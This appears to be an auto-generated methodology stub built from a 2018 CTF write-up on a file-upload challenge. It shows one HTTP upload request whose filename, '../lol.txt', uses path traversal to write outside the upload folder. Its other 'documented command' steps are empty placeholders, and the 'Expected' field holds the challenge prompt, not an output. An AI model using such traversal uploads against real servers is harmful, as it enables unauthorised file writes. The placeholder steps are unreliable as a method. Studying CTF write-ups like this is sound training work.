# web01

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3DB1A907831BF4C7`
> Repository: perfectblue/ctf-writeups
> Original path: 2018/whitehat-grandprix-2018/web01.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/whitehat-grandprix-2018/web01.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** 2018
**Difficulty:** 

## Description

Public 2018 write-up for web01.

## Concept

Reproduce the documented solution for web01 and recover the flag.

## Objective

Reproduce the documented solution for web01 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

burpsuite, netcat, python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
POST / HTTP/1.1
Host: web01.grandprix.whitehatvn.com
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:61.0) Gecko/20100101 Firefox/61.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-GB,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: http://web01.grandprix.whitehatvn.com/
Content-Type: multipart/form-data; boundary=---------------------------13214009622098986519196351465
Content-Length: 630
Cookie: XXX
Connection: close
Upgrade-Insecure-Requests: 1

-----------------------------13214009622098986519196351465
Content-Disposition: form-data; name="file"; filename="../lol.txt"
Content-Type: application/octet-stream

HACKED

-----------------------------13214009622098986519196351465--

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** manhndd is running a service file upload at web01.grandprix.whitehatvn.com, it is restored every 2 minutes. Every 1 minute after service starts, he ssh into server to check /var/secret. Can you get it?

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2018/whitehat-grandprix-2018/web01.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/whitehat-grandprix-2018/web01.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
